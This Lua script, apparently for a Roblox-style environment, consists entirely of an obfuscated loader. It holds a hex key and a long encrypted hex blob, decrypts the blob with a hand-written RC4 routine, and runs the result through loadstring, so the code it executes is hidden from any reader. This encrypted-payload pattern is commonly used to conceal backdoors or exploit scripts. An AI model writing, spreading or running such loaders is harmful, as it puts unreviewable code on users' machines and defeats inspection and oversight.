--[[ ⚓ El Capitan on top ]]
local k="b45a954c6d8b1c2d07e7d4199f60da8fd3bcc5bbb9a77b183eb92a564b3116a9"
local d="9bb9760bf3f3f8a818bf67e887d6b44a82cb4485fef6bee9b303daa92a7bbf5fd91b86e20ed556f3214bc931435dcd6d8a8b79dc7ce38528eaff468ca30171b156802773662513b71d2f4b6c395d77dd6514ec6ecdf2baca5dcac50dde63d9d05ca69f98c60e75225f6ef93eb949561b95fb9c9bd3f0538d7361e170b9ae6d2bd3ca33e3df6153320fac6dc2d9f22c855ba0929e5f06fe3d7b36210a77b70deb5e5fdb1fba2a04cde2e5fb13690674e6045a4371fe2bfe796aa77514c18bfc7fdac8a68a0719cdd37e95ee59fb35a660b0bd416e3f9d4192a95b903433c8e1374a5f1a28f1ebb967d9b238584d9c3d8d905bb1b4e219003ecf0e3e29bfce0c59cc8b2eeb98b1e6bf0c4e4d293b2a97a6d3bb79b9d0b7f0818944332e6b4a8dbf1b7e86f21e4715727586763a1c808d978215d10c21655391564d7a05bb88932905e95a8448b472f4ba08d953600e51bc9b6933f3224e5b36e478da0ffe83c5fa64116f480dc72848ed6b41561518c76e43dab634350f6b74ed066bd83354183aaf78c05722547584da9bdc9807dc8ea2189a6327"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
